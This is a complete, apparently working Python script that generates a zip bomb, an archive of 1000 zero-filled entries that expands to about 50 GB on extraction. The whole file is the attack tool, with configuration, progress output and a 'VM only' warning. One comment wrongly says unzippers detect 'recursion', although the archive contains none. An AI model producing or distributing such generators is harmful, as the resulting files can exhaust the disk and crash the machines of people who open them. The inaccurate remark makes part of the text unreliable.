#!/usr/bin/env python3
"""
Tiny Zip Bomb – no arguments, no temp file.
Default: creates bomb.zip that extracts to 50 GB.
"""

import zipfile
import os
import sys
import time

# ===== CONFIGURATION (edit if you like) =====
TARGET_GB = 50                    # total uncompressed size in GB
OUTPUT_ZIP = "bomb.zip"           # output file name
NUM_FILES = 1000                  # number of files in the zip
# ============================================

def format_size(bytes):
    for unit in ['B', 'KB', 'MB', 'GB', 'TB']:
        if bytes < 1024.0:
            return f"{bytes:.2f} {unit}"
        bytes /= 1024.0
    return f"{bytes:.2f} PB"

def main():
    total_bytes = TARGET_GB * 1024 * 1024 * 1024
    bytes_per_file = total_bytes // NUM_FILES

    print(f"🚀 Generating zip bomb: {TARGET_GB} GB uncompressed")
    print(f"   Using {NUM_FILES} files, each {format_size(bytes_per_file)}")
    print("   This will create a small zip file – no huge temp file needed.\n")

    # Create a bytes object of zeros – this is the payload for every file
    # Using a large chunk for efficiency (but memory usage is ~bytes_per_file)
    payload = b'\x00' * bytes_per_file

    start_time = time.time()
    with zipfile.ZipFile(OUTPUT_ZIP, 'w', zipfile.ZIP_DEFLATED) as zf:
        for i in range(NUM_FILES):
            # Create a ZipInfo to set the uncompressed size explicitly
            info = zipfile.ZipInfo(f"file_{i:04d}.bin")
            info.compress_type = zipfile.ZIP_DEFLATED
            info.file_size = bytes_per_file   # this tells the extractor the true size

            # Write the same payload (zeros) into this entry
            zf.writestr(info, payload)

            # Progress indicator
            if (i + 1) % 100 == 0 or i == NUM_FILES - 1:
                elapsed = time.time() - start_time
                print(f"\r  Progress: {i+1}/{NUM_FILES} files  |  Elapsed: {elapsed:.1f}s", end='')
                sys.stdout.flush()

    print("\n")  # newline after progress

    zip_size = os.path.getsize(OUTPUT_ZIP)
    print(f"✅ Zip bomb created: {OUTPUT_ZIP} ({format_size(zip_size)})")
    print(f"   Uncompressed total: {format_size(total_bytes)}")
    print("\n⚠️  WARNING: Extracting this file will write 50 GB to disk!")
    print("   Only do this inside a VM with no important data.")
    print("   Many unzippers will detect the recursion and refuse to extract.")
    print("   Try: unzip -l bomb.zip   to see the huge uncompressed sizes.\n")

if __name__ == "__main__":
    main()
